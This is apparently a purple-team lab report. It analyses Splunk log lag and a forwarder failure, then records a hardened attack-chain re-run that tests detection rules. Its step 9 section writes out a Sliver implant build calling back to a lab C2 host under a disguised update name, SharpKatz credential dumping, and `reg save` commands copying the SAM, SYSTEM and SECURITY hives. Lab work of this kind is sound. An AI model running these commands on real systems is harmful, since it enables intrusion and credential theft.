17:25:11, **15.250 s** together, which is inside the step. On the same assumption, the two rows are
reconciled exactly if the firewall log stood 0.10 to 0.25 s ahead of the sensor before the corrections,
which the first row allows.

**The DC's clock fell behind and was put right; its firewall log fell behind with it and was not.** The
sensor's clock did not step: the five-minute check of [the section above](#what-sets-it-off) starts at
second 47.1 of the cycle in 27 of the 28 cycles from 16:50 to 19:05, across the whole step.

**So the rule is: the firewall log runs behind by the sum of the clock corrections made since the
service last started.** A reboot clears it. That settles the mechanism left open on 15 December, in
[its own section](#the-mechanism-is-not-established), and it is the same fault.

**It holds on all three hosts, in fourteen of the sixteen windows that can test it.** Splunk keeps the
time at which it indexed each record, so `_indextime - _time` measures the lag directly, record by
record. On days without a lag its median is 5 to 18 s, the ordinary trip of a record from the event to
the index. There are 33 windows of five records or more with a lag of ten minutes or more. Seven of them
arrived within a single minute and are backlogs. Ten, on the two workstations, have no list of `4616`
corrections back to the host's last boot, because those lists were read from 1 December and that boot
was earlier. Sixteen are left to test the rule. Nine match on the corrections in the index, by median:

| Host, and when the records arrived | Records | Corrections since boot | Measured | Difference |
| ---------------------------------- | ------- | ---------------------- | -------- | ---------- |
| HYDRA-DC, 13 Nov, 02:39 to 03:10 | 325 | 101,319 s | 101,320 s | +1 s |
| HYDRA-DC, 6 Dec, 14:47 to 16:15 | 71 | 29,083 s | 29,095 s | +12 s |
| HYDRA-DC, 15 Dec, 14:17 to 15:35 | 255 | 798,709 s | 798,710 s | +1 s |
| THEPUNISHER, 4 Dec, 00:28 to 01:43 | 10 | 22,620 s | 22,632 s | +12 s |
| THEPUNISHER, 4 Dec, 12:27 to 21:32 | 298 | 60,651 s | 60,663 s | +12 s |
| THEPUNISHER, 6 Dec, 14:45 to 15:58 | 15 | 32,806 s | 32,820 s | +14 s |
| THEPUNISHER, 15 Dec, 14:43 to 15:52 | 28 | 804,071 s | 804,124 s | +53 s |
| SPIDERMAN, 6 Dec, 03:08 to 03:44 | 28 | 13,799 s | 13,809 s | +10 s |
| SPIDERMAN, 15 Dec, 14:28 to 15:54 | 34 | 796,589 s | 796,589 s | 0 s |

Corrections are summed to the last minute of each window. Four windows have some inside them, HYDRA-DC's
on 13 November, SPIDERMAN's on 6 December and both workstations' on 15 December, so there the sum and
the median need not describe the same records. On 6 December that decides the row. A correction of 62 s
came at 03:44:05, in SPIDERMAN's last minute, and it is left out of the sum: the median lies below the
sum that includes it, so it describes records from before. With it, the difference would be -52 s.

Eight of the nine differ by no more than the ordinary trip. In the ninth, THEPUNISHER on 15 December,
the Windows time service was setting the clock back and `vmtoolsd.exe` forward again while the records
were being written, which may account for the rest.

**Five more match once the DC's own log is read.** On the corrections in the index these five were short
by one to 21 days. The DC's System log, read on 23 December, holds
[the corrections that Splunk never received](#which-days-this-reaches-and-which-it-does-not), and with
them every window of that host matches:

| Host, and when the records arrived | Records | Corrections since boot | Measured | Difference |
| ---------------------------------- | ------- | ---------------------- | -------- | ---------- |
| HYDRA-DC, 11 Nov, 19:27 to 20:28 | 594 | 98,038 s | 98,042 s | +4 s |
| HYDRA-DC, 24 Nov, 13:36 to 14:08 | 101 | 1,087,787 s | 1,087,799 s | +12 s |
| HYDRA-DC, 3 Dec, 15:55 to 17:56 | 446 | 1,871,252 s | 1,871,260 s | +8 s |
| HYDRA-DC, 4 Dec, 00:15 to 02:59 | 107 | 1,893,661 s | 1,893,672 s | +11 s |
| HYDRA-DC, 4 Dec, 12:27 to 19:24 | 268 | 1,921,141 s | 1,921,154 s | +13 s |

A correction of 10 s in the last minute of the first of these windows is left out, for the reason above.

**The last two do not match.** Both are from 6 December, THEPUNISHER from 02:05 to 03:44 and SPIDERMAN
from 14:45 to 15:58, and exceed their corrections by 71 s and by 1,261 s. In both, a backlog of older
records arrived in the window's first minute, which can pull a median up.

**One more was predicted before it was read.** On 22 December THEPUNISHER's firewall log ran 424 s
behind, while [none of its Windows logs were reaching the index](#thepunisher-sent-no-windows-logs-for-eight-hours-and-seven-alerts-went-unanswered---22-dec-2026).
If the rule holds, the corrections still missing had to add up to between 404 and 419 s, the lag less a
trip of 5 to 20 s. When the logs were delivered after midnight, they held one correction, of **411 s**.
The 14 records indexed before it had taken 1 to 13 s to arrive, and the 15 after it took 423 to 425 s.

**Two residuals left open on 22 December are explained.** SPIDERMAN's log had come out eleven seconds
further behind than its corrections account for, which is within the ordinary trip of a record, 12 to
13 s on that host. HYDRA-DC's had come out eighteen minutes further behind, because that figure set the
last record in the file against the current clock. Moved forward by the lag, that record was written at
15:05:39 (UTC+1), and the clock was read at 15:24:01.

**SPIDERMAN's third sample of 15 December is a test of its own.** Its lag is six seconds longer than the
second's, and a correction of **+5.205 s** at 15:18:30 local falls between them, at 15:17:19 and
15:18:44. The model moves by 5.2 s where the measurement moves by 6, which is the same step within the
second the log keeps.

**Phase 11 carried no lag.** SPIDERMAN rebooted at 16:13:35 UTC on 4 December, after its last clock
correction that day at 12:01:28 UTC, and phase 11 ran at 18:25:42 local. Its lag of 22 days had ended
with the first of five reboots that afternoon, at 16:00:57 local (UTC+1). From 16:13 to 23:29 local, 114
of its 115 firewall records reached the index in 12 s by median; one took 985 s, at 17:44, and is not
explained. Zeek and the firewall log agreeing to the second is therefore not luck, and
[the packet-for-packet agreement](coverage-matrix-3-step-7.md#two-instruments-measured-15-december-agreeing-packet-for-packet)
stands on a second footing.

**No other figure in this section is touched by the offset.** Every lag here runs from a query to its
late reply, both on the sensor's clock, and drops are matched to replies by server and port rather than
by time.

### Which days this reaches, and which it does not

Measured by `_indextime - _time`, by the day on which the records arrived, except where a cell names
`4616`. The firewall log did not exist on any host before 10 November:

| Arrived | HYDRA-DC | THEPUNISHER | SPIDERMAN |
| ------- | -------- | ----------- | --------- |
| 10 Nov | none | none | none |
| 11 Nov, before the evening reboot | 1d 3h 14m | 1d 3h 15m | 1d 3h 16m |
| 11 Nov, from 21:56 | none | 1h 02m | 1h 03m |
| 13 Nov | 1d 4h 09m | 1d 5h 04m, then 1d 5h 19m | 1d 5h 20m |
| 24 Nov | 12d 14h 10m | 12d 15h 52m | 12d 16h 07m |
| 3 Dec | 21d 15h 48m | none | 21d 18h 09m |
| **4 Dec, step 7 by night**, 00:15 to 04:28 | 21d 22h 01m | 6h 17m | 22d 0h 30m, then 22d 1h 23m |
| **4 Dec, step 7 by day**, from 12:27 | **22d 5h 39m** | **16h 51m** | 22d 9h 12m to 16:00, then none |
| 5 Dec | none | none | none |
| 6 Dec, 02:05 to 03:44 | none | 1h 44m, from `4616` | 3h 50m |
| 6 Dec, afternoon | 8h 05m | 9h 07m | 7h 17m, from `4616` |
| 15 Dec, before the reboot | 9d 5h 52m | 9d 7h 22m | 9d 5h 16m |
| 22 Dec | up to 37.6 s, from `4616` | 7 min from 17:15 | none |

> **Corrected 23 December.** This section first gave HYDRA-DC 101,319 s, 1 day 4h 09m, through step 7.
> That was the sum of the corrections it could find, and it said that the figure assumed no suspend.
> There were several. Measured by arrival, the DC's log was **21 days 22h** behind in the night of step
> 7 and **22 days 5h 39m** in the afternoon, about nineteen times as much.

**The before-run is untouched**, because the firewall log did not exist on 6 November. It was created on
10 November, as [the bundle 3b section](coverage-matrix-2-hardening.md#the-intended-instrument-does-not-exist-and-cannot-be-repaired)
records. **Nothing in the step 7 column rests on a lagging log either**: phase 11 is SPIDERMAN's log
after its reboot, and Zeek, and no cell cites the firewall log of HYDRA-DC or THEPUNISHER.

**The sum of `4616` in the index is not the lag, because Splunk does not hold every clock change.** Five
resumes moved the DC's clock and left nothing in the index, neither Security `4616` nor Kernel-General
`1` from the System log, which agree there on eleven corrections of a minute or more. The DC's own
System log has all five, so Windows wrote them and they were never delivered:

| On the DC (UTC+1) | Clock moved forward by |
| ----------------- | ---------------------- |
| 11 Nov, 19:25:39 | 1d 3h 13m 58s |
| 24 Nov, 13:34:49 | 11d 10h 01m 08s |
| 3 Dec, 15:53:59 | 9d 1h 37m 46s |
| **4 Dec, 00:13:36** | 6h 13m 28s |
| **4 Dec, 12:23:18** | 7h 38m 00s |

**What else was lost with them was measured, and step 7 is not touched.** Windows numbers the records of
each channel in order, so a gap between two records that arrived is a record that did not. From 16:30 on
3 December to 19:00 on 4 December, over every forwarded Windows channel of the three hosts, there are
nine gaps, and all nine are at a resume:

| Resume (UTC+1) | Records missing | First record after it |
| -------------- | --------------- | --------------------- |
| HYDRA-DC, 4 Dec 00:13:36 | 85: Security 36, Sysmon 22, TaskScheduler 21, System 6 | within 2 s |
| HYDRA-DC, 4 Dec 12:23:18 | 99: Security 46, TaskScheduler 29, Sysmon 15, System 9 | within 3 s |
| THEPUNISHER, 4 Dec 12:24:22 | 1: Application | at once |

The phases of step 7 ran from 00:36 to 03:52 and from 13:04 to 18:49, and in both spans no record is
missing on any host. SPIDERMAN lost none at the same two resumes. Why the DC did is not established, and
its other three resumes were not measured this way. The query, which can prove the same for any run:

```spl
index=* (host=HYDRA-DC OR host=THEPUNISHER OR host=SPIDERMAN) (sourcetype=WinEventLog OR sourcetype=XmlWinEventLog) earliest="12/03/2026:16:30:00" latest="12/04/2026:19:00:00"
| rex field=_raw "(?:RecordNumber=|<EventRecordID>)(?<record>\d+)"
| eval record=tonumber(record)
| dedup host source record
| sort 0 host source record
| streamstats current=f last(record) AS previous, last(_time) AS previous_time BY host source
| eval missing=record-previous-1
| where missing>0
| sort 0 -missing
| eval gap_start=strftime(previous_time,"%m-%d %H:%M:%S"), gap_end=strftime(_time,"%m-%d %H:%M:%S")
| table host source gap_start gap_end missing
```

SPIDERMAN's `4616` has the last three of the DC's suspends, as 9d 2h 02m, 6h 15m and 7h 42m; its list
was read from 1 December, so the first two were not checked. On 3 December that list holds two forward
corrections of nine days, ten minutes apart, while its lag grew by one of them, so a step back between
the two is missing there as well. SPIDERMAN's own log was not read.

The query for the lag, for all three hosts. A lag is constant between two corrections, where a backlog
arrives within a minute or two with a different delay on every record; windows of the second kind are
left out of the tables above:

```spl
index=* sourcetype=firewall earliest="11/01/2026:00:00:00"
| eval late=_indextime-_time, day=strftime(_indextime,"%m-%d"), step=round(late/1800)/2
| stats count, min(_indextime) AS first, max(_indextime) AS last, median(late) AS seconds BY host day step
| eval first=strftime(first,"%H:%M"), last=strftime(last,"%H:%M"), seconds=round(seconds)
| table host day first last count seconds
| sort host day first
```

**HYDRA-DC was 37.6 s behind three hours and a quarter after its boot on 22 December, and it grows.**
`vmtoolsd.exe` corrected the DC's clock four times in that span, by 5.8 to 13.3 s each, so that day the
DC lost about twelve seconds an hour and the log kept every one of them. On 15 December it ran for an
hour after its reboot and needed one correction, of 5.6 s, so the rate is not a constant of the machine.
The lag belongs in the pre-flight of the next run and again at its end, with the reboot that clears it.

### What is not established

- **How one guest's IPv6 connections stop the whole service.** The setting and the timing are
  measured. The mechanism inside the NAT service is not.
- **Why 182 late replies passed the firewall when 358 did not.** As far as the DNS service's own
  counter can say, they reached it and were discarded there: `Unmatched responses received` rose by 51
  between 17:25 and 17:41, while Zeek saw 45 late replies without a drop record. The dropped ones are
  later on the whole, a median of 44 s against 17 s before 17:25, but the ranges overlap, so a single
  state timeout in the firewall does not explain the split.
- **What share of names fails.** An attempt is one query to one server, and a name that fails costs
  several. The DNS service's counters give failed recursions instead: 327 of 1,636, 20%, from its
  start to 17:41.

### The queries

Pairing each late reply with its query, each drop with its late reply, and the two clocks. Field names
are translated, the logic is as run:

```spl
index=* earliest="12/22/2026:16:40:00" latest="12/22/2026:17:45:00" ((sourcetype=firewall host=HYDRA-DC "DROP UDP") OR (sourcetype=zeek source="*conn.log"))
| rex field=_raw "DROP UDP (?<fw_srv>\S+) 192\.168\.182\.135 53 (?<fw_port>\d+) "
| rex field=_raw "^(?<zts>[\d.]+)\t\S+\t192\.168\.182\.135\t(?<z_port>\d+)\t(?<z_srv>\S+)\t53\tudp\t(?:\S+\t){9}(?<op>\d+)\t\S+\t(?<rp>\d+)\t"
| eval srv=coalesce(fw_srv,z_srv), port=coalesce(fw_port,z_port)
| where isnotnull(srv)
| eval kind=case(isnotnull(fw_srv),"drop", tonumber(op)=0,"late", true(),"query"), tok=if(kind="query",zts."|".rp,null())
| sort 0 _time
| streamstats max(tok) AS q BY srv port
| eval d=split(q,"|"), t_late=if(kind="late",_time,null()), t_drop=if(kind="drop",_time,null()), lag=t_late-tonumber(mvindex(d,0)), q_rp=if(kind="late",tonumber(mvindex(d,1)),null())
| stats count(t_late) AS late, count(t_drop) AS dropped, min(t_late) AS t_late, min(t_drop) AS t_drop, max(q_rp) AS q_rp, min(lag) AS lag BY srv port
| where late>0 OR dropped>0
| eval pair=case(late>0 AND dropped>0,"late and dropped", late>0,"late, passed", true(),"dropped, not late")
| eval query=case(isnull(q_rp),"not found", q_rp=0,"unanswered", true(),"already answered")
| eval clock=if(late=1 AND dropped=1,t_late-t_drop,null()), period=if(strftime(coalesce(t_late,t_drop),"%H:%M")<"17:25","1 before 17:25","2 after")
| stats sum(late) AS late, sum(dropped) AS dropped, min(lag) AS min_s, median(lag) AS med_s, max(lag) AS max_s, min(clock) AS clock_min, max(clock) AS clock_max BY period pair query
```

By day:

```spl
index=* sourcetype=zeek source="*conn.log" "192.168.182.135" earliest="11/01/2026:00:00:00" latest="12/22/2026:17:45:00"
| rex field=_raw "^[\d.]+\t\S+\t192\.168\.182\.135\t\d+\t\S+\t53\tudp\t(?:\S+\t){9}(?<op>\d+)\t\S+\t(?<rp>\d+)\t"
| where isnotnull(op)
| eval day=strftime(_time,"%Y-%m-%d"), late=if(tonumber(op)=0,1,0), none=if(tonumber(op)>0 AND tonumber(rp)=0,1,0), ok=if(tonumber(op)>0 AND tonumber(rp)>0,1,0)
| stats sum(ok) AS answered, sum(none) AS no_reply, sum(late) AS late BY day
| eval pct=round(100*no_reply/(answered+no_reply),1)
```

The five-minute table is the second extraction with the `duration` column added, grouped by
`tonumber(strftime(_time,"%M"))%5`. The table by guest captures the sender instead of fixing it, marks
each minute with the DC's unanswered count through `eventstats`, and splits at five.

The trigger, which an earlier search missed because it grouped by destination and the destination
rotates:

```spl
index=* sourcetype=zeek source="*conn.log" earliest="12/22/2026:16:50:00"
| rex field=_raw "^[\d.]+\t\S+\t(?<src>\S+)\t\d+\t(?<dst>\S+)\t(?<port>\d+)\t(?<proto>\w+)\t"
| where match(src,"^(fd15|fe80)") AND NOT match(dst,"^(ff0|fe80|fd15)")
| eval phase=_time%300, cycle=floor(_time/300)
| stats count, dc(cycle) AS cycles, dc(dst) AS addresses, min(phase) AS first, median(phase) AS middle, stdev(phase) AS spread, values(dst) AS examples BY src port proto
```

**One trap, because it gave a wrong answer first.** Taking the start of the reply's own flow as the
time of the query returns a lag near zero for every late reply, which reads as "the firewall drops
timely replies". `orig_pkts = 0` on all of those flows is what shows that Zeek saw no query in
them.

### The test

It changes nothing and doubles as a pre-flight check. A stall shows as a maximum near 12,000 ms. Eleven
minutes cover at least two cycles:

```powershell
& {
  $end = (Get-Date).AddMinutes(11); $rows = [ordered]@{}
  while ((Get-Date) -lt $end) {
    $min = [DateTime]::UtcNow.ToString("HH:mm")
    if (-not $rows.Contains($min)) { $rows[$min] = [pscustomobject]@{ UTC = $min; Lookups = 0; Slow = 0; MaxMs = 0 } }
    $ms = [int](Measure-Command { Resolve-DnsName "x$(Get-Random).google.com" -Server 8.8.8.8 -Type A -DnsOnly -ErrorAction SilentlyContinue | Out-Null }).TotalMilliseconds
    $rows[$min].Lookups++
    if ($ms -gt 1000) { $rows[$min].Slow++ }
    if ($ms -gt $rows[$min].MaxMs) { $rows[$min].MaxMs = $ms }
    Start-Sleep -Milliseconds 300
  }
  $rows.Values | Format-Table -AutoSize
}
```

## THEPUNISHER sent no Windows logs for eight hours, and seven alerts went unanswered - 22 Dec 2026

From its boot at about 16:50 on 22 December until 00:58:31 the next day, no Windows event log from
THEPUNISHER reached the index: no Security, System, Sysmon, PowerShell or Defender. Perfmon, the
firewall log and the file inputs of the same forwarder kept arriving, so the host looked healthy.
It is the only host in phases 9b and 10, the source in phase 11, and one of two in phases 8 and 12. A
step 9 run in that state would have recorded misses that say nothing about detection.

### The cause is a thirty-second limit at start

`splunkd.log` on the host, with the thread names left out:

```text
12-22-2026 16:52:40.712 +0100 ERROR ModularInputs - Introspecting scheme=WinEventLog: killing process, because executing it took too long (over 30000 msecs).
12-22-2026 16:52:41.259 +0100 ERROR ModularInputs - Unable to initialize modular input "WinEventLog" defined in the system context: Introspecting scheme=WinEventLog: script running failed (exited with code 255)..
```

When the forwarder starts, it runs the input once to learn what it accepts, and gives it thirty seconds.
On 15 December the Windows log input answered in 2.4 s. On 22 December it had not answered after thirty,
so the forwarder killed it, and it did not try again. Eight hours later `splunkd.exe` and
`splunk-perfmon.exe` were still running from the boot, and `splunk-winevtlog.exe` was not there. Why the
answer took so long that time was not measured.

**It is rare, and it is not the first time.** That log goes back to 24 March 2026 and records this check
92 times. It completed 90 times and was killed twice: 22 December, and **25 October at 00:25:39**.
The second falls inside the 67-minute outage that
[`config/README.md`](../config/README.md#what-the-redeployment-turned-up-on-the-way) describes as inputs
that had wedged. From that moment on they had not wedged, they had failed to start. Why the forwarder was
starting then, about seven minutes after the last Windows event it had delivered, was not traced.

### The repair recovers the eight hours, late

`Restart-Service SplunkForwarder` brought the input back. It reads each log on from where it had
stopped, so the eight hours were delivered after the fact: at 01:03 the index held 39,902 Windows events
since the boot, the oldest from 16:50:50, and Security and Sysmon were current to the minute. That count
was not compared with the host's own logs. The pack's scheduled detections look back 24 hours, so they
would still have seen those events, up to eight hours late.

### The rule found it, and nobody responded

`Purple - Telemetry Gap` was
[written after the October outage](../detections/README.md#the-pipeline-health-search-and-the-one-bug-found-by-reading),
for exactly this. It runs every fifteen minutes, and it returned a result in **every one of its 32 runs
from 17:00 to 00:45**. The run before those, at 16:45, came before the boot, and the one after them, at
01:00, came after the repair; neither had a result. With repeats inside an hour suppressed, that made
**seven alerts** in `_audit`: 17:00, 18:15, 19:15, 20:30, 21:45, 22:45 and 00:00. The records counted
here carry a count and not the host, but THEPUNISHER met the rule's condition at each of the 32 runs.

So the answer was there ten minutes after the boot. The check made at 17:18 did not ask for it. It asked
only for each host's newest **firewall** record, because that was the log that had failed a week
earlier, and from THEPUNISHER that one was still arriving. The host was taken as healthy for seven more
hours, and the silence was found from an absence, when its boot was missing from a list of `6005`.

**No finding of 22 December rests on the missing logs.** They use Zeek, the logs of HYDRA-DC and
SPIDERMAN, and the firewall logs, and the list of THEPUNISHER's clock corrections used that day ends on
15 December.

### What changes

The run gains a step and not a rule: after the reboot, [the pre-flight of step
9](README.md#build-sequence) now checks the Security and Sysmon channels of each host, and asks whether
the three pipeline rules have found anything. Starting the forwarder later, or restarting it some
minutes after boot, might make this rarer or shorter. Neither is applied before step 9, because it would
change the estate the run measures.

## Step 9 - hardened kill-chain re-run with steady internet (phases 8-12) - measured 25-26 Dec 2026

Step 9 is the third kill-chain run, phases 8-12 only, against the ~~fully hardened and patched~~ hardened
estate (corrected 28 December 2026: [the DC is years behind on
updates](coverage-matrix-2-hardening.md#the-lever-that-works-is-the-policy-not-the-service)), with steady internet and IPv6 off (`ms_tcpip6` disabled on all three Windows hosts, carried
over from [the 22 December NAT fix](#the-dcs-dns-replies-arrive-late-and-the-nats-ipv6-is-the-reason---measured-22-dec-2026)).
It sits beside the before-run and step 7 as a third state rather than replacing either: the three
runs differ in internet condition and address family as well as in hardening, so this is recorded
as its own column, not a rewrite of step 7's.

**Pre-flight.** `preflight-step9-hardening.ps1` ran on all three hosts about an hour after a cold
boot: HYDRA-DC 26 pass / 2 CHECK, THEPUNISHER 22 pass / 1 CHECK, SPIDERMAN 21 pass / 1 CHECK. Full
detail is in [`infrastructure/hardening-baseline.md`](infrastructure/hardening-baseline.md#step-9-pre-flight-reading-25-december-2026).
Three controls had drifted since November - `Directory Service Access` auditing off on all three,
`LDAPServerIntegrity` back to `1` on the DC, LLMNR back on on both workstations - and none of the
three touch phases 8-12. ~~`DefaultDomainSupportedEncTypes` stays unresolved for the same reason it
was unresolved in November: the script reads the wrong registry path.~~ (Corrected 28 December 2026: the
script reads the right path, and [the value is in the wrong
one](coverage-matrix-2-hardening.md#the-enforcement-was-a-preference-and-the-zero-was-client-behaviour).) None of this blocked the run.

**Defender signatures did not move during the run.** `Get-MpComputerStatus` on all three hosts
before the first foothold and again after phase 12 both read `1.467.168.0`
(`AntivirusSignatureVersion` and `AntispywareSignatureVersion` identical). Every result below is
against one unchanging signature set, not a set that updated mid-run.

**Foothold.** Fresh Sliver build, codename `FLEXIBLE_COACH`, `generate --mtls 192.168.182.133:443
--os windows --arch amd64 --format exe`, saved as `GlobalProtect_Update.exe`, SHA-256
`041aa8bb18efc3362bd5d4706947dec332ee26f3bff851373bd0106698c4044d`, 34,759,168 bytes. Served from
Kali's existing Apache (`chmod 644`, confirmed `curl` 200) and pulled with `Invoke-WebRequest` /
`Start-Process` as the ~~unprivileged~~ everyday account on each workstation - no elevation attempted, matching
step 7's privilege-gap measurement intent (corrected 28 December 2026: `frankcastle` is a local administrator). Defender did not react to delivery or execution on
either host.

- SPIDERMAN: session `f8895793`, `MARVEL\pparker`, Medium integrity, no `SeDebugPrivilege`, no
  `SeImpersonatePrivilege`. Step 7's SPIDERMAN foothold was `peterparker`; the account name differs
  and the integrity class and privilege set - what phase 8's measurement actually depends on - do
  not.
- THEPUNISHER: session `433fd484`, `frankcastle`, High integrity, `SeDebugPrivilege Enabled`. Same
  account as step 7's Phase 9b session.

**Scope note.** Step 7's own Phase 8 section is SPIDERMAN-and-THEPUNISHER at the foothold level;
its SPIDERMAN *continuation* (SplunkUniversalForwarder scripted-input privilege escalation to
SYSTEM, then a SAM dump via VSS) is a second attack chain grafted onto that section, not part of
the formal Phase 9b scope. Step 9 does not repeat that continuation - it measures phases 8-12 as
the phase register defines them, on both hosts for phase 8 and on THEPUNISHER only for 9b, matching
step 7's own dedicated Phase 9b section rather than its Phase 8 addendum.

### Phase 8 - LSASS Access (SharpKatz via execute-assembly), step 9

**SPIDERMAN.** `execute-assembly /var/www/html/SharpKatz.exe --Command logonpasswords` from
session `f8895793`. Output: the system-info banner followed by "Run in High integrity context" -
the same unreliable message step 7 already established is not a privilege indicator in this
environment. `getprivs` confirms the real state: Medium integrity, no `SeDebugPrivilege`, no
`SeImpersonatePrivilege`.

Escalation was attempted and failed, with one false start on the way: `migrate --pid 2776` was
tried first and "succeeded" instantly - and was wrong to try, because `2776` was the implant's own
PID from the preceding `getprivs`, making it a no-op self-migration rather than a privilege test.
Corrected by taking `services.exe`'s PID (`872`, a genuine SYSTEM-owned process) from `ps` and
migrating to that instead:

```
getsystem         -> [!] Access is denied.
migrate --pid 872 -> [!] Access is denied. (rpc FailedPrecondition)
```

```splunk
index=* EventCode=10 TargetImage="*lsass*" host="SPIDERMAN" earliest=-30m
| table _time, SourceImage, GrantedAccess
```

13 rows, all `MsMpEng.exe` or `svchost.exe`, none from the implant. SharpKatz never reached
`OpenProcess` on `lsass.exe` - the attack stopped at the privilege gap, identical mechanism to
step 7's SPIDERMAN result.

**THEPUNISHER.** Same command from session `433fd484`. Output: the system-info banner only, then
silent termination - no "High integrity" message, no credentials, no error. This is step 7's
"round 2" signature exactly: SharpKatz detects `RunAsPPL=1` at startup and self-aborts before
calling `OpenProcess`, even though `frankcastle` holds `SeDebugPrivilege` at High integrity.

```splunk
index=* EventCode=10 TargetImage="*lsass*" host="THEPUNISHER" earliest=-30m
| table _time, SourceImage, GrantedAccess
```

4 rows, all `svchost.exe`. Defender check (`EventCode IN (1116,1117)`, both hosts, same window):
0 rows - SharpKatz was not flagged on either host.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#10` LSASS Access (SPIDERMAN, no PPL) | foothold Medium integrity, no SeDebug; `getsystem`/`migrate` denied; EventCode=10 did not fire | same mechanism, different account (`pparker`); 13 benign EventCode=10 rows, none from the implant | M - ✗ silent, structural |
| `#10` LSASS Access (THEPUNISHER, RunAsPPL=1) | PPL causes SharpKatz to self-abort before `OpenProcess`; no EventCode=10; control erases telemetry | identical signature, same account (`frankcastle`); 4 benign rows, none from the implant | M - ⊘ blocked |
| Defender - SharpKatz detection (both hosts) | silent on all runs | silent | M |

**A separate `#10` firing in the step-9 window, unrelated to the attack.** The shipped rule - which does not yet carry the held `C:\Windows\Sysmon64.exe` exclusion - fired once at 18:20:03 on 25 December on a benign `Sysmon64.exe` read of `lsass.exe` on HYDRA-DC (`GrantedAccess 0x1fffff`, the handle opened at 18:09:27.338). That is in the pre-flight / reboot window, about six hours before the foothold landed (00:01 on 26 December), so it is not an attack-time event, and HYDRA-DC is outside the phase-8 host scope in any case. The same benign reader was recorded on 30 and 31 October in the before-run write-up, so this is a repeat of a known false positive rather than a new one, and it is the one the held Sysmon64 exclusion targets. Running the shipped `#10` verbatim over a window containing it returns that single row and nothing from the implant or any attack process.

### Phase 9b - SAM Hive Dump (THEPUNISHER, frankcastle), step 9

Same technique as step 7's dedicated Phase 9b: local admin at High integrity, RunAsPPL makes an
LSASS dump pointless so it was not attempted, and `reg save` proceeds directly without an
escalation step. Session `433fd484` (pre-crisis - see Phase 10 below for what happened to this
session immediately afterward), same `reg save HKLM\<hive> C:\Windows\Temp\<name>_tp.hive /y`
structure as the original run, three hives:

```
C:\Windows\Temp\sam_tp.hive
C:\Windows\Temp\system_tp.hive
C:\Windows\Temp\security_tp.hive
```

All three returned "The operation completed successfully." Defender did not block any of them.
Unlike the original Phase 9b, the hives were not downloaded or run through `impacket-secretsdump`
this time - step 7 already extracted and cracked the hashes behind these three hives, and step 9's
purpose is the rule coverage, not re-proving credential material that does not change between
runs.

Confirmation comes from Sysmon process-creation (`EventCode=1`). The Security `4688` events for these
three `reg.exe` launches exist and do carry their command line: the "include command line in process
creation events" audit setting is on across the estate (the step-9 pre-flight reads it `= 1` on all
three hosts), the Splunk Add-on for Windows exposes that field as `Process_Command_Line` rather than
`CommandLine`, and the scheduled `#7` rule - which keys on `4688` `Process_Command_Line` - in fact
fired on these three on the instance at 00:20:02. An earlier version of this cell filtered a
reconstructed `CommandLine="*reg save*"` and got nothing; that was the wrong field name, not a blank
channel (and `reg.exe`'s own line reads `reg  save` with a double space, so even the right field needs
care). Sysmon `EventCode=1` is used here regardless, because it carries the full command line and the
parent chain in one place:

```splunk
index=* EventCode=1 host="THEPUNISHER" Image="*reg.exe" earliest="12/26/2026:00:14:00" latest="12/26/2026:00:16:00"
| table _time, Image, CommandLine, ParentImage, ParentCommandLine
| sort _time
```

| `_time` | `CommandLine` | `ParentCommandLine` |
| ------- | ------------- | ------------------- |
| 00:14:50.288 | `reg  save HKLM\SAM C:\Windows\Temp\sam_tp.hive /y` | `cmd.exe /c "reg save HKLM\SAM C:\Windows\Temp\sam_tp.hive /y"` |
| 00:15:03.411 | `reg  save HKLM\SYSTEM C:\Windows\Temp\system_tp.hive /y` | `cmd.exe /c "reg save HKLM\SYSTEM C:\Windows\Temp\system_tp.hive /y"` |
| 00:15:11.826 | `reg  save HKLM\SECURITY C:\Windows\Temp\security_tp.hive /y` | `cmd.exe /c "reg save HKLM\SECURITY C:\Windows\Temp\security_tp.hive /y"` |

Three rows, one per hive, each `reg.exe` parented by `cmd.exe` and that `cmd.exe` parented in turn by
`C:\Temp\GlobalProtect_Update.exe` (confirmed separately in the `4688` process tree) - independent
confirmation the commands ran from the implant, not typed at a console. Which row is which hive is
read directly from the command line, not inferred from the order the operator typed.

| Cell | Step 7 | Step 9 | Mark |
| ---- | ------ | ------ | ---- |
| `#7` SAM Hive Dump (THEPUNISHER) | all three hives via `reg save`, Defender silent | same three hives, same command structure, Defender silent, confirmed independently in Sysmon `EventCode=1` | M - ✓ fires |
| `#10` LSASS Access (THEPUNISHER) | not attempted, RunAsPPL makes it pointless | same | M |

### Phase 10 - Scheduled Task Persistence (THEPUNISHER, frankcastle), step 9

**The registration survived a C2 outage it did not cause.** A `Register-ScheduledTask` one-liner
was sent through `execute -o powershell.exe` from session `433fd484` to build a task named
`\Updater`, running as SYSTEM, with a PowerShell download-cradle action. The console showed a long
spinner and no return; the operator pressed `Ctrl+Z`, which does not interrupt a single hung
command in this Sliver console - it suspends the entire `sliver-server` process, and both live
implant connections broke (`yamux: broken pipe`) at the same moment. Recovery was `exit` on the
accidentally-started second, empty `sliver-server` instance and `fg` on the original suspended one;
both implants reconnected on their own a few seconds later, as new sessions: THEPUNISHER `4d194f76`
(`frankcastle`), and SPIDERMAN produced two - `bfadcb59` and a duplicate, `c7d62ed5`, left over from
the Phase 8 self-migration mistake's second session. `bfadcb59` was used for everything after.

Whether the registration itself had already finished before the terminal appeared to hang, or
finished during the hang and before the suspend, is not separately known - what is known is that it
finished **before the connection broke**:

```splunk
index=* EventCode=4698 Account_Name!="*$" host="THEPUNISHER" earliest=-30m
| table _time, Task_Name, Account_Name
```

One row, `_time` `00:16:42.323` on 26 December - a good two minutes before the `yamux` errors at
roughly `00:18`-`00:19`. No repeat of the registration was needed.

The exact field values, taken by running `#9`'s own `rex`/`eval` pipeline from
[`../detections/splunk/purple_lab/default/savedsearches.conf`](../detections/splunk/purple_lab/default/savedsearches.conf)
verbatim against the raw `4698` rather than reading pre-extracted fields (the named fields
`task_command` / `task_args` / `task_runas` do not exist until that `rex` runs - an ad-hoc `table`
on the bare field names returns them blank, which looks like a miss and is not one):

```splunk
source="WinEventLog:Security" EventCode=4698 Account_Name!="*$"
| rex "<Command>(?<task_command>[^<]+)</Command>"
| rex "<Arguments>(?<task_args>[^<]+)</Arguments>"
| rex "<UserId>(?<task_runas>[^<]+)</UserId>"
| eval runas_system=if(task_runas=="S-1-5-18" OR upper(task_runas)=="SYSTEM" OR upper(task_runas)=="NT AUTHORITY\\SYSTEM",1,0)
